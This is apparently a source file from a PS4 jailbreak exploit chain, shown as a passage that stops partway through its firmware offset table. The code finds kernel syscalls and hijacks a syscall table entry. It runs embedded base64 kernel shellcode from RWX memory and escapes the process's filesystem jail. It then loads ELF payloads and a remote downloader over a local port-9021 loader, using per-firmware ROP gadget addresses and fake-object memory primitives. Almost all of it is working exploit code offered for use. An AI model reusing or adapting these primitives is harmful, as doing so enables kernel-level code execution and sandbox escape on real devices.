const MAIN_CORE = 7;
const syscalls = new Map();

const k_proc_pid = 0xb0;
const k_pipe_sigio = 0xd0;
const k_filedesc_sizeof = 8;
const k_filedesc_fdt_ofiles = 0;
const k_in6p_outputopts = 0x118;
const k_ip6po_rthdr = 0x68;
const k_ip6po_tclass = 0xb0;

function init_syscalls() {
  if (syscalls.size > 0) {
    logger.info(`Already found ${syscalls.size} syscalls !!`);
    return;
  }

  const size = 0x40000;
  const base = libkernel_base;
  const pattern = [0x48, 0xc7, 0xc0, 0xff, 0xff, 0xff, 0xff, 0x49, 0x89, 0xca, 0x0f, 0x05];
  const pattern_end = pattern.length - 1;

  const u8 = new Uint8Array(ArrayBuffer.from(base, size));

  let i = 0;
  let match = 0;
  let offset = 0;
  while (offset < size) {
    const b = u8[offset];
    const c = pattern[i];

    if (b === c || c === 0xff) {
      if (i === 0) {
        match = offset;
      }

      i++;

      if (i === pattern_end) {
        const addr = base.add(match);
        const id = arw.view(addr).getInt32(3, true);

        syscalls.set(id, addr);

        i = 0;
      }
    } else {
      i = 0;
    }

    offset++;
  }

  logger.info(`Found ${syscalls.size} syscalls !!`);
}

function get_syscall(id) {
  if (!syscalls.has(id)) {
    throw new Error(`Unable to find syscall ${id} !!`);
  }

  return syscalls.get(id);
}

async function exploit() {
  const exploitChain = storage.getNumber('exploitChain');

  if (exploitChain == EXPLOIT_CHAINS.WOBKOT_LAPSE) {
    await load_script('src/wobkot/lapse.js');
  } else {
    await load_script('src/wobkot/ps4/afterglow.js');
  }

  await exploit_main();
}

function make_pipe() {
  const pair_addr = mem.alloc(8);

  if (!fn.hasOwnProperty('pipe')) {
    fn.pipe = new NativeFunction(0x2a, 'number');
  }

  if (fn.pipe.invoke(pair_addr) === -1) {
    throw new SyscallError('Unable to create pipe !!');
  }

  const rp = arw.view(pair_addr).getInt32(0, true);
  const wp = arw.view(pair_addr).getInt32(4, true);

  mem.free(pair_addr);

  return [rp, wp];
}

function patch_proc(p, kp) {
  const p_fd = kview(p).getBInt(0x48, true);
  const kp_fd = kview(kp).getBInt(0x48, true);

  // Allow root file system access
  const root_vnode = kview(kp_fd).getBInt(0x10, true);

  kview(p_fd).setBInt(0x10, root_vnode, true); // fd_rdir
  kview(p_fd).setBInt(0x18, root_vnode, true); // fd_jdir
}

async function post_jailbreak() {
  const sysent_661_addr = kernel_base.add(impl.k_sysent_661);
  logger.debug(`sysent_661_addr: ${sysent_661_addr}`);

  const jmp_qword_ptr_rsi_addr = kernel_base.add(impl.k_jmp_qword_ptr_rsi);
  logger.debug(`jmp_qword_ptr_rsi_addr: ${jmp_qword_ptr_rsi_addr}`);

  const sy_narg = kview(sysent_661_addr).getUint32(0, true);
  const sy_call = kview(sysent_661_addr).getBInt(8, true);
  const sy_thrcnt = kview(sysent_661_addr).getUint32(0x2c, true);

  logger.debug(`sy_narg: ${sy_narg}`);
  logger.debug(`sy_call: ${sy_call}`);
  logger.debug(`sy_thrcnt: ${sy_thrcnt}`);

  kview(sysent_661_addr).setUint32(0, 2, true);
  kview(sysent_661_addr).setBInt(8, jmp_qword_ptr_rsi_addr, true);
  kview(sysent_661_addr).setUint32(0x2c, 1, true);

  const shellcode_u8 = Uint8Array.from(atob(impl.k_shellcode), (c) => c.charCodeAt(0));

  const size = shellcode_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_SHARED | MAP_FIXED;

  const exec_fd = fn.jitshm_create.invoke(0, size, prot);
  logger.debug(`exec_fd: ${exec_fd}`);
  if (exec_fd === -1) {
    throw new SyscallError('Unablet to create JIT shared memory with rwx !!');
  }

  const mapping_addr = new BInt('0x920100000');

  if (fn.mmap.invoke(mapping_addr, size, prot, flags, exec_fd, 0).eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} with rwx !!`);
  }

  mem.copy(mapping_addr, shellcode_u8.buffer.data(), shellcode_u8.length);

  const ret = fn.kexec.invoke(mapping_addr);
  logger.debug(`kexec_ret: ${ret}`);
  if (ret === -1) {
    throw new SyscallError(`Unable to kexec ${mapping_addr} !!`);
  }

  kview(sysent_661_addr).setUint32(0, sy_narg, true);
  kview(sysent_661_addr).setBInt(8, sy_call, true);
  kview(sysent_661_addr).setUint32(0x2c, sy_thrcnt, true);

  await load_payload();
}

// ===== LUDORA DOWNLOADER (PRE-HEN,兼容 goldhen + nexHEN) =====
// 编排逻辑抽到 deliverPayload.js 的 runLudoraInjection,三引擎共用;这里提供 wobkot
// 引擎的 bootElfldr / readDlStatus 两个适配器。wobkot 的 fn.open 直接吃字符串路径,
// fn.read 返回 BigInt,读回用 ArrayBuffer.from(addr, len) 包装 DataView。
async function inject_ludora(payload_path) {
  if (typeof runLudoraInjection !== "function") return;

  const mark = (t, m) => logger.info(`[ludora:${t}] ${m}`);
  const state = (msg) => logger.info(msg);

  mark("LUDORA-VER", "selfip-v2");

  // 读 elfldr 落盘诊断日志(/data/nexHEN/elfldr.log → /data/elfldr.log)上屏。
  // wb 越狱下 GoldHEN 没起、FTP 拉不到 /data,只能靠 WebKit 进程裸 syscall 直接读
  // 文件(与 read_dl_status 同理)。用于定位 connect 9021 卡在哪一环(spawn/bind/vnet)。
  const dump_elfldr_log = function (tag) {
    try {
      const paths = ['/data/nexHEN/elfldr.log', '/data/elfldr.log'];
      for (let pi = 0; pi < paths.length; pi++) {
        const p = paths[pi];
        const fd = fn.open.invoke(p, 0, 0);            // O_RDONLY
        if (fd < 0) { mark(tag, "open-fail " + p + " fd=" + fd); continue; }
        // wb 启动前已 rename 归档旧日志,此处文件只含本次运行内容(小文件),
        // 直接从 0 读整个文件即可。不用 lseek:off_t 传 BigInt 会被
        // NativeFunction 拒(报 "Invalid value of type bigint at arg1")。
        const BUF = 8192;
        const buf = mem.alloc(BUF);
        const n = Number(fn.read.invoke(fd, buf, BUF));
        fn.close.invoke(fd);
        if (n <= 0) { mem.free(buf); mark(tag, "empty " + p); continue; }
        const u8 = new Uint8Array(ArrayBuffer.from(buf, n));
        let s = "";
        for (let i = 0; i < n; i++) s += String.fromCharCode(u8[i]);
        mem.free(buf);
        mark(tag, "==== " + p + " (" + n + "B) ====");
        const lines = s.split("\n");
        for (let li = 0; li < lines.length; li++) {
          if (lines[li].trim().length) mark(tag, lines[li]);
        }
        return;
      }
      mark(tag, "no log file (both paths open-fail)");
    } catch (e) {
      mark(tag, "threw:" + (e && e.message ? e.message : String(e)));
    }
  };

  const boot_elfldr = async function () {
    try {
      // 每次 wb 启动前把旧日志 rename 归档(wk_ 前缀),避免与光盘路径的历史日志
      // append 混杂在同一文件里,保证本次跑完 /data/elfldr.log 只含 wb 本次内容。
      // FreeBSD SYS_rename=128;rename 原子替换,wk_* 已存在会被覆盖。
      try {
        if (!fn.hasOwnProperty('rename')) {
          fn.rename = new NativeFunction(128, 'number');
        }
        const r1 = fn.rename.invoke('/data/elfldr.log', '/data/wk_elfldr.log');
        const r2 = fn.rename.invoke('/data/nexHEN/elfldr.log', '/data/wk_nexHEN_elfldr.log');
        mark("ELFLDR2-RENAME", "elfldr.log->wk_elfldr.log r=" + r1 + " nexHEN r=" + r2);
      } catch (e) {
        mark("ELFLDR2-RENAME", "threw:" + (e && e.message ? e.message : String(e)));
      }
      // 优先用越狱前预取的内存缓冲(越狱后 fetch 读 AppCache 资源会挂,见 main.js 预取)。
      // 预取没拿到(失败/挂起超 5s)→ 带 ?wb= 查询串绕过 AppCache 走网络重下,再套 15s 超时
      // 兜底不再无限挂。成功/超时/错误分别 mark,一次真机即可定案。
      let bin_u8 = null;
      let src = "none";
      if (window.__elfldrBin) {
        bin_u8 = await Promise.race([
          window.__elfldrBin,
          new Promise(function (r) { setTimeout(function () { r(null); }, 5000); })
        ]);
        if (bin_u8) src = "prefetch";
      }
      if (!bin_u8) {
        mark("ELFLDR2-FETCH", "prefetch-miss, fallback net");
        try {
          bin_u8 = await new Promise(function (resolve, reject) {
            var done = false;
            var t = setTimeout(function () { if (!done) { done = true; reject(new Error("fetch-timeout")); } }, 15000);
            load_file("./includes/payloads/Bins/elfldr.bin?wb=" + Date.now()).then(
              function (b) { if (!done) { done = true; clearTimeout(t); resolve(b); } },
              function (e) { if (!done) { done = true; clearTimeout(t); reject(e); } }
            );
          });
          src = "net";
        } catch (e) {
          mark("ELFLDR2-FETCH", "err:" + (e && e.message ? e.message : String(e)));
          return false;
        }
      }
      mark("ELFLDR2-SIZE", bin_u8.length + "B src=" + src);   // 459928=v15 / 459416=v13 / ~440168=标准版
      const size = bin_u8.length.alignUp(PAGE_SIZE);
      const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
      const flags = MAP_PRIVATE | MAP_ANONYMOUS;

      const entry_addr = fn.mmap.invoke(0, size, prot, flags, -1, 0);
      if (entry_addr.eq(-1)) { mark("ELFLDR2-MAP", "mmap failed"); return false; }

      mem.copy(entry_addr, bin_u8.buffer.data(), bin_u8.length);

      const pthread_addr_addr = mem.alloc(8);
      // elfldr 入口 _start(void) 无参数(arg 会被 bootstrap 的 lea rdi 覆盖),与 HEN
      // payload 的 arg=0 一致,故这里也传 0,与 load_bin 完全对齐。
      if (fn.pthread_create.invoke(pthread_addr_addr, 0, entry_addr, 0)) {
        mark("ELFLDR2-CREATE", "pthread_create failed");
        return false;
      }

      const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
      const pthread_id = arw.view(pthread_addr).getBInt(0, true);
      mark("ELFLDR2-INJECT", "thread=" + pthread_id);

      // 对齐 load_bin:必须 pthread_join 等 elfldr main 返回。nexHEN fork 的 elfldr
      // main 不是长期驻留,而是「特权提升(patch ptrace / qaflags / ucred prison /
      // proc rootdir) → elfldr_spawn_legacy 用 rfork 拉出独立 socksrv 进程监听 9021
      // → 恢复 → 返回」。若不 join,这些作用于 WebKit 进程的特权操作与主线程(JS)并发,
      // 会在 ELFLDR2-INJECT 之后让整个 PS4 卡死,wait_elfldr 的 connect 轮询永远跑不到。
      const ret_addr = mem.alloc(8);
      if (fn.pthread_join.invoke(pthread_addr, ret_addr)) {
        mark("ELFLDR2-JOIN", "join failed");
        return false;
      }
      const ret = arw.view(ret_addr).getInt32(0, true);
      mark("ELFLDR2-JOIN", "ret=" + ret);
      dump_elfldr_log("ELFLDR2-LOG");
      return true;
    } catch (e) {
      mark("ELFLDR2-THREW", (e && e.message) ? e.message : String(e));
      return false;
    }
  };

  let _stAddr = 0;
  const read_dl_status = function () {
    try {
      if (!_stAddr) _stAddr = mem.alloc(32);
      const fd = fn.open.invoke('/data/.ludora_dl_status', 0, 0);
      if (fd < 0) return null;
      const n = fn.read.invoke(fd, _stAddr, 32);
      fn.close.invoke(fd);
      if (n !== 32n) return null;
      return new DataView(ArrayBuffer.from(_stAddr, 32));
    } catch (e) { return null; }
  };

  // 12.52 wobkot 的 jail loopback 与宿主 loopback 隔离:elfldr/socksrv 在宿主(prison0)
  // 监听 0.0.0.0:9021,报真实接口 IP(实测 192.168.3.90/wlan0)。jail 里的 127.0.0.1 连不到
  // 它(ECONNREFUSED),必须用 PS4 真实接口 IP 连。用「UDP connect 到 8.8.8.8:53 →
  // getsockname」取本机源 IP:UDP connect 无握手、无需回包,只要机器有默认路由(越狱链路
  // 本来就要联网下 COS)即返回;即使 8.8.8.8 被 null-route,内核仍按路由表选源地址。
  let _selfIp = null;
  const get_self_ip = function () {
    if (_selfIp) return _selfIp;
    try {
      const sock = fn.socket.invoke(2, 2, 0);          // AF_INET, SOCK_DGRAM
      if (sock < 0) { mark("LUDORA-SELFIP", "socket-fail"); return null; }
      const saAddr = mem.alloc(16);
      mem.bset(saAddr, 16, 0);
      const saU8 = new Uint8Array(ArrayBuffer.from(saAddr, 16));
      saU8[0] = 16; saU8[1] = 2;                        // sin_len, AF_INET
      saU8[2] = 0; saU8[3] = 53;                        // sin_port=53(网络字节序)
      saU8[4] = 8; saU8[5] = 8; saU8[6] = 8; saU8[7] = 8; // 8.8.8.8
      if (fn.connect.invoke(sock, saAddr, 16) !== 0) {
        let es = "";
        try { es = " errno=" + errno() + "(" + strerror() + ")"; } catch (e) {}
        mem.free(saAddr); fn.close.invoke(sock);
        mark("LUDORA-SELFIP", "connect-fail" + es); return null;
      }
      mem.bset(saAddr, 16, 0);
      const lenAddr = mem.alloc(4);
      const lenU8 = new Uint8Array(ArrayBuffer.from(lenAddr, 4));
      lenU8[0] = 16; lenU8[1] = 0; lenU8[2] = 0; lenU8[3] = 0; // socklen_t=16(小端)
      const r = fn.getsockname.invoke(sock, saAddr, lenAddr);
      fn.close.invoke(sock);
      const ipU8 = new Uint8Array(ArrayBuffer.from(saAddr, 16));
      mem.free(saAddr); mem.free(lenAddr);
      if (r !== 0) { mark("LUDORA-SELFIP", "getsockname-fail r=" + r); return null; }
      if (ipU8[4] === 0 && ipU8[5] === 0 && ipU8[6] === 0 && ipU8[7] === 0) {
        mark("LUDORA-SELFIP", "0.0.0.0"); return null;
      }
      const ip = ipU8[4] + "." + ipU8[5] + "." + ipU8[6] + "." + ipU8[7];
      _selfIp = ip;
      mark("LUDORA-SELFIP", ip);
      return ip;
    } catch (e) { mark("LUDORA-SELFIP", "threw:" + (e && e.message ? e.message : String(e))); return null; }
  };
  // 把 "a.b.c.d" 写进 sockaddr_in 的 sin_addr(saU8[4..7]);取不到则回退 127.0.0.1。
  const set_sa_ip = function (saU8, ipStr) {
    if (ipStr) {
      const p = ipStr.split(".");
      if (p.length === 4) {
        saU8[4] = parseInt(p[0], 10) & 0xff;
        saU8[5] = parseInt(p[1], 10) & 0xff;
        saU8[6] = parseInt(p[2], 10) & 0xff;
        saU8[7] = parseInt(p[3], 10) & 0xff;
        return true;
      }
    }
    saU8[4] = 127; saU8[5] = 0; saU8[6] = 0; saU8[7] = 1;
    return false;
  };

  // 等 elfldr 真正监听 9021。用 connect syscall 轮询 PS4 真实接口 IP:9021(12.52 wobkot
  // 的 jail loopback 与宿主隔离,127.0.0.1 连不到)。默认的
  // probeElfLoader(XHR GET 局域网 IP)判定太松(onload 即 true、404 也算通),会在
  // elfldr 未就绪时误判,导致后续 POST 下载器 post-failed。
  const wait_elfldr = async function (timeoutMs) {
    try {
      const _targetIp = get_self_ip();
      mark("ELFLDR2-WAIT", "start target=" + (_targetIp || "?") + ":9021");
      const saAddr = mem.alloc(16);
      mem.bset(saAddr, 16, 0);
      const saU8 = new Uint8Array(ArrayBuffer.from(saAddr, 16));
      saU8[0] = 16;                          // sin_len
      saU8[1] = 2;                           // AF_INET
      saU8[2] = (9021 >> 8) & 0xff;          // sin_port 高字节
      saU8[3] = 9021 & 0xff;                 // sin_port 低字节
      set_sa_ip(saU8, get_self_ip());          // sin_addr=PS4 真实接口 IP(12.52 loopback 隔离)
      let sock = -1;
      let attempts = 0;
      const deadline = Date.now() + (timeoutMs || 10000);
      while (sock < 0 && Date.now() < deadline) {
        sock = fn.socket.invoke(2, 1, 0);     // AF_INET, SOCK_STREAM
        if (sock >= 0) {
          const c = fn.connect.invoke(sock, saAddr, 16);
          attempts++;
          // connect 失败时立刻读 errno(close 之前,close 会改 errno)。裸 syscall 只
          // 返回 -1,真 errno 在 _error;据此一锤定音区分 EPERM(1,jail 隔离)与
          // ECONNREFUSED(61,socksrv 未监听)、ENETUNREACH(51)等。
          if (c !== 0) {
            let es = "";
            try { es = " errno=" + errno() + "(" + strerror() + ")"; } catch (e) {}
            if (attempts <= 5) mark("ELFLDR2-WAIT", "probe#" + attempts + " connect=" + c + es);
            fn.close.invoke(sock);
            sock = -1;
          } else {
            mark("ELFLDR2-WAIT", "probe#" + attempts + " connect=0 OK");
          }
        }
        if (sock < 0) await new Promise(function (r) { setTimeout(r, 150); });
      }
      if (sock < 0) {
        mark("ELFLDR2-WAIT", "connect-timeout attempts=" + attempts);
        dump_elfldr_log("ELFLDR2-LOG2");
        return false;
      }
      mark("ELFLDR2-WAIT", "connected");
      fn.close.invoke(sock);
      return true;
    } catch (e) {
      mark("ELFLDR2-WAIT-THREW", (e && e.message) ? e.message : String(e));
      return false;
    }
  };

  // 用 syscall 直连 9021 手写 HTTP GET 下发下载器,绕开 XHR 跨域 CORS(PS4 EAWebKit
  // 对 loopback 跨域 XHR 的响应读取不稳)。与 sendUriToElfldr 构造相同的 dlUrl/path,
  // 只是把 HTTP 请求经 fn.socket/connect/write/read 裸发,不看 CORS。读回响应头:
  //   "HTTP/1.1 200" → elfldr 的 payload_readhttp 解析成功、已回 200(成功)
  //   "414 ..."/"[elfldr.elf] ..."/空 → elfldr 侧解析失败或 URI 超长(失败)
  const send_uri_syscall = function (url, payloadName, onDone, args) {
    const finish = (ok) => { if (typeof onDone === "function") onDone(ok); };
    try {
      var ip = get_self_ip() || "127.0.0.1";
      var fileName = payloadName || "ludora_downloader.elf";
      var dlUrl = url;
      // 保持 https 直下:elfldr.bin(440168B)是 wobkot/slopkit 共用的标准版,链接
      // libSceHttp + libSceSsl(带 http_ssl_cb),能直接 TLS 到 COS;slopkit(chain_poops.js)
      // 用同一 elfldr.bin 直接 https 下载 downloader 且已真机闭环验过,这里不再降级 http。
      if (args) dlUrl += (dlUrl.indexOf("?") === -1 ? "?" : "&") + "args=" + encodeURIComponent(args);
      dlUrl += (dlUrl.indexOf("?") === -1 ? "?" : "&") + "pipe=0";
      var path = "/" + encodeURIComponent(fileName) + "?uri=" + encodeURIComponent(dlUrl);
      var req = "GET " + path + " HTTP/1.1\r\nHost: " + ip + ":9021\r\nConnection: close\r\n\r\n";

      // 构造 sockaddr_in(PS4 真实接口 IP:9021),与 wait_elfldr 相同
      const saAddr = mem.alloc(16);
      mem.bset(saAddr, 16, 0);
      const saU8 = new Uint8Array(ArrayBuffer.from(saAddr, 16));
      saU8[0] = 16;                          // sin_len
      saU8[1] = 2;                           // AF_INET
      saU8[2] = (9021 >> 8) & 0xff;          // sin_port 高字节
      saU8[3] = 9021 & 0xff;                 // sin_port 低字节
      set_sa_ip(saU8, ip);                         // sin_addr=PS4 真实接口 IP

      const sock = fn.socket.invoke(2, 1, 0);
      if (sock < 0) { mem.free(saAddr); mark("LUDORA-SEND", "socket-failed"); finish(false); return; }
      if (fn.connect.invoke(sock, saAddr, 16) !== 0) {
        mem.free(saAddr); fn.close.invoke(sock); mark("LUDORA-SEND", "connect-failed"); finish(false); return;
      }
      mem.free(saAddr);

      const reqU8 = Uint8Array.from(req, (c) => c.charCodeAt(0));
      const reqAddr = mem.alloc(reqU8.length + 1);
      mem.copy(reqAddr, reqU8.buffer.data(), reqU8.length);
      fn.write.invoke(sock, reqAddr, reqU8.length);
      mem.free(reqAddr);

      // 循环读到 EOF(elfldr 处理完 close)或读满上限。elfldr 的 payload_readhttp 会先写
      // 200 头,若随后 uri_get_content 下载 downloader_url 失败,再写
      // "[elfldr.elf] Error reading HTTP payload" 于 body。只读一次只能看到 200 头,
      // 会把「下载失败」误判成成功。读到 EOF 才能看到 body 里的错误。
      const respAddr = mem.alloc(512);
      let respStr = "";
      let total = 0;
      while (total < 4096) {
        const n = Number(fn.read.invoke(sock, respAddr, 512));
        if (n <= 0) break;
        const respU8 = new Uint8Array(ArrayBuffer.from(respAddr, n));
        for (let i = 0; i < respU8.length; i++) respStr += String.fromCharCode(respU8[i]);
        total += n;
      }
      mem.free(respAddr);
      fn.close.invoke(sock);

      const is200 = respStr.indexOf("HTTP/1.1 200") === 0;
      const isErr = respStr.indexOf("Error reading") !== -1 ||
        respStr.indexOf("Error spawning") !== -1;
      if (is200 && !isErr) {
        mark("LUDORA-SEND", "syscall-200-ok");
        finish(true);
      } else if (isErr) {
        mark("LUDORA-SEND", "syscall-err:" + (respStr ? respStr.slice(0, 120) : "<empty>"));
        finish(false);
      } else {
        mark("LUDORA-SEND", "syscall-non200:" + (respStr ? respStr.slice(0, 120) : "<empty>"));
        finish(false);
      }
    } catch (e) {
      mark("LUDORA-SEND", "syscall-threw:" + (e && e.message ? e.message : String(e)));
      finish(false);
    }
  };

  try {
    await runLudoraInjection(payload_path, {
      bootElfldr: boot_elfldr,
      waitForElfldr: wait_elfldr,
      readDlStatus: read_dl_status,
      sendUri: send_uri_syscall,
      state: state,
      mark: mark
    });
  } catch (e) {
    mark("DOWNLOADER-THREW", (e && e.message) ? e.message : String(e));
  }
}

async function load_payload() {
  const payload_path = sessionStorage.getItem("payload_path");
  if (!isPayloadElf(payload_path)) {
    await inject_ludora(payload_path);
  }
  if (isPayloadElf(payload_path)) {
    const elfLoaderAvailable = await probeElfLoader();

    if (!elfLoaderAvailable) {
      load_bin("./includes/payloads/Bins/elfldr.bin");
    }

    await new Promise(function (resolve) { setTimeout(resolve, 2000); });
    Loadpayloadlocal(payload_path, getPayloadName(payload_path), "jailbreak");
  } else {
    load_bin();
  }
}

async function load_bin(payload) {
  const payload_path = payload ? payload : sessionStorage.getItem("payload_path");
  const bin_u8 = await load_file(payload_path);

  const size = bin_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_PRIVATE | MAP_ANONYMOUS;

  const entry_addr = fn.mmap.invoke(0, size, prot, flags, -1, 0);
  logger.debug(`entry_addr: ${entry_addr}`);
  if (entry_addr.eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} !!`);
  }

  mem.copy(entry_addr, bin_u8.buffer.data(), bin_u8.length);

  const pthread_addr_addr = mem.alloc(8);

  if (fn.pthread_create.invoke(pthread_addr_addr, 0, entry_addr, 0)) {
    throw new Error('Unable to create bin thread !!');
  }

  const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
  const pthread_id = arw.view(pthread_addr).getBInt(0, true);

  logger.info(`Created bin thread with id ${pthread_id} !!`);

  const ret_addr = mem.alloc(8);

  if (fn.pthread_join.invoke(pthread_addr, ret_addr)) {
    throw new Error(`Unable to join thread ${pthread_id} !!`);
  }

  const ret = arw.view(ret_addr).getInt32(0, true);

  logger.info(`bin returned ${ret} !!`);

  mem.free(pthread_addr_addr);
}

const impl_map = {
  9: {
    0: {
      k_kl_lock: 0x3977f0,
      k_sysent_661: 0x1107f00,
      k_evf_cv_desc: 0x7f6f27,
      k_jmp_qword_ptr_rsi: 0x4c7ad,

      k_shellcode:
        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wAAAL7rAAAAv+sAAABBuOsAAABBuesEAABBupDp//9IgcLtxQQAZomBdGhiAMaBzQoAAOvGgf0TJwDrxoFBFCcA68aBvRQnAOvGgQEVJwDrxoGtFicA68aBXRsnAOvGgS0cJwDrZomxX3FiAMeBkAQAAAAAAADGgcIEAADrZom5uQQAAGZEiYG1BAAAxoEGGgAA62ZEiYmLCwgAZkSJkcSuIwDGgX+2IwDrx4FAGyIASDHAw8aBKmMWADfGgS1jFgA3x4EgBRABAgAAAEiJkSgFEAHHgUwFEAEBAAAADyDASA0AAAEADyLADyDASCX///7/DyLAuOsGAABBu+tIAAAx0jH2ZomBQ1pBAL8BAAAASLhBg7+gBAAAAEG4AQAAAEiJgUtaQQC4BAAAAEG5SYv//2aJgV1aQQC4BAAAAGaJgWpaQQC4BQAAAGaJgYJaQQC4BQAAAGZEiZkBWkEAx4FZWkEASYuH0MaBX1pBAADHgWZaQQBJi7ewxoFsWkEAAMeBflpBAEmLh0DGgYRaQQAAx4GLWkEASYu3IGaJgY9aQQDGgZFaQQAAx4GjWkEASY2/wGaJkadaQQDGgalaQQAAx4GvWkEASY2/4GaJsbNaQQDGgbVaQQAAx4HCWkEASY2/AGaJucZaQQDGgchaQQAAx4HOWkEASY2/IGZEiYHSWkEAxoHUWkEAAGZEiYnfWkEAxoHhWkEA/w8gwEgNAAABAA8iwDHAww==',

      lk__error: 0xcb80,
      lc_strerror: 0x394f0,
      get lc_getcontext() {
        return libc_base.add(0x24f04);
      },

      wk_pthread_create: 0x4648,
      wk_pthread_join: 0x4678,
      wk_expm1_builtin: 0x1d23560,
      wk___imp___error: 0x2f4a4d0,
      wk___imp_strerror: 0x2f4a520,
      wk_TypedArray_m_mode: 0x1c,
      wk_JSFunction_m_function: 0x28,
      wk_ArrayBuffer_m_contents_m_data: 0x10,
      wk_ArrayBuffer_m_contents_m_sizeInBytes: 0x24,
      wk_JSGlobalObject_m_vm_topEntryFrame: 0x9ee0,

      get wk_RET() {
        return webkit_base.add(0x32);
      },
      get wk_LEAVE_RET() {
        return webkit_base.add(0x8db5b);
      },
      get wk_POP_R8_RET() {
        return webkit_base.add(0x1a7ef1);
      },
      get wk_POP_R9_RET() {
        return webkit_base.add(0x422571);
      },
      get wk_POP_R11_RET() {
        return webkit_base.add(0x620df9);
      },
      get wk_POP_R12_RET() {
        return webkit_base.add(0x85ec71);
      },
      get wk_POP_R13_RET() {
        return webkit_base.add(0x1da461);
      },
      get wk_POP_R14_RET() {
        return webkit_base.add(0x1f4d5);
      },
      get wk_POP_R15_RET() {
        return webkit_base.add(0x31968f);
      },
      get wk_POP_RAX_RET() {
        return webkit_base.add(0x51a12);
      },
      get wk_POP_RBX_RET() {
        return webkit_base.add(0xbe5d0);
      },
      get wk_POP_RCX_RET() {
        return webkit_base.add(0x657b7);
      },
      get wk_POP_RDX_RET() {
        return webkit_base.add(0x986c);
      },
      get wk_POP_RDI_RET() {
        return webkit_base.add(0x319690);
      },
      get wk_POP_RSI_RET() {
        return webkit_base.add(0x1f4d6);
      },
      get wk_POP_RBP_RET() {
        return webkit_base.add(0xb6);
      },
      get wk_POP_RSP_RET() {
        return webkit_base.add(0x4e293);
      },
      get wk_ADD_RAX_RDI_RET() {
        return webkit_base.add(0x1299643);
      },
      get wk_MOV_RSP_RDI_RET() {
        return webkit_base.add(0x2048062);
      },
      get wk_MOV_QWORD_PTR_RDI_RAX_RET() {
        return webkit_base.add(0x613b);
      },
      get wk_MOV_RAX_QWORD_PTR_RDI_RET() {
        return webkit_base.add(0x22be90);
      },
      get wk_MOV_QWORD_PTR_RDI_RSI_RET() {
        return webkit_base.add(0x1e7a470);
      },
      get wk_PUSH_QWORD_PTR_RBX_JMP_QWORD_PTR_RAX() {
        return webkit_base.add(0x2236a71);
      },
      make_fake_container(jscell) {
        const container = {
          jscell: jscell, // NaN-boxed, fix later
          butterfly: null, // becomes 0x2, fix later
          vector: arw.victim,
          length_and_mode: true, // becomes 0x7, fix later
        };

        delete container.butterfly; // becomes 0

        return container;
      },
      make_master(victim_addr) {
        arw.victim.setBInt(0x10, victim_addr, true);
        arw.victim.setUint32(impl.wk_TypedArray_m_mode, 1, true); // TypedArrayMode:OversizeTypedArray
      },
      fix_victim() {
        const victim_addr = arw.addrof(arw.victim);
        logger.debug(`victim_addr: ${victim_addr}`);

        arw.view(victim_addr).setInt32(0x18, -1, true);
      },
      ab_fake(ab, addr, len) {
        const ab_addr = arw.addrof(ab);
        const m_impl = arw.view(ab_addr).getBInt(0x10, true);
        const m_data = arw.view(m_impl).getBInt(0x10, true);

        ab.m_data = m_data;

        arw.view(m_impl).setBInt(0, 2, true); // DeferrableRefCountedBase::m_refCount
        arw.view(m_impl).setBInt(impl.wk_ArrayBuffer_m_contents_m_data, addr, true);
        arw.view(m_impl).setBInt(impl.wk_ArrayBuffer_m_contents_m_sizeInBytes, len, true);
      },
      ab_free(ab) {
        const ab_addr = arw.addrof(ab);
        const m_impl = arw.view(ab_addr).getBInt(0x10, true);

        arw.view(m_impl).setBInt(0, 0, true); // DeferrableRefCountedBase::m_refCount
        arw.view(m_impl).setBInt(impl.wk_ArrayBuffer_m_contents_m_data, ab.m_data, true);
        arw.view(m_impl).setBInt(impl.wk_ArrayBuffer_m_contents_m_sizeInBytes, 0, true);
      },
      ab_data(ab) {
        const ab_addr = arw.addrof(ab);
        const m_impl = arw.view(ab_addr).getBInt(0x10, true);

        return arw.view(m_impl).getBInt(impl.wk_ArrayBuffer_m_contents_m_data, true);
      },
    },
    3: {
      k_kl_lock: 0x3959f0,
      k_sysent_661: 0x1103f00,
      k_evf_cv_desc: 0x7f4ce7,
      k_jmp_qword_ptr_rsi: 0x5325b,
      k_shellcode:
        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wAAAL7rAAAAv+sAAABBuOsAAABBuesEAABBupDp//9IgcKbMAUAZomBNEhiAMaBzQoAAOvGgX0QJwDrxoHBECcA68aBPREnAOvGgYERJwDrxoEtEycA68aB3RcnAOvGga0YJwDrZomxH1FiAMeBkAQAAAAAAADGgcIEAADrZom5uQQAAGZEiYG1BAAAxoEGGgAA62ZEiYmLCwgAZkSJkZSrIwDGgU+zIwDrx4EQGCIASDHAw8aB2mIWADfGgd1iFgA3x4EgxQ8BAgAAAEiJkSjFDwHHgUzFDwEBAAAADyDASA0AAAEADyLADyDASCX///7/DyLAuOsGAABBu+tIAAAx0jH2ZomBszlBAL8BAAAASLhBg7+gBAAAAEG4AQAAAEiJgbs5QQC4BAAAAEG5SYv//2aJgc05QQC4BAAAAGaJgdo5QQC4BQAAAGaJgfI5QQC4BQAAAGZEiZlxOUEAx4HJOUEASYuH0MaBzzlBAADHgdY5QQBJi7ewxoHcOUEAAMeB7jlBAEmLh0DGgfQ5QQAAx4H7OUEASYu3IGaJgf85QQDGgQE6QQAAx4ETOkEASY2/wGaJkRc6QQDGgRk6QQAAx4EfOkEASY2/4GaJsSM6QQDGgSU6QQAAx4EyOkEASY2/AGaJuTY6QQDGgTg6QQAAx4E+OkEASY2/IGZEiYFCOkEAxoFEOkEAAGZEiYlPOkEAxoFROkEA/w8gwEgNAAABAA8iwDHAww==',
    },
    0x50: {
      k_kl_lock: 0x85ee0,
      k_sysent_661: 0x1100ee0,
      k_evf_cv_desc: 0x769a88,
      k_jmp_qword_ptr_rsi: 0x15a6d,
      k_shellcode:
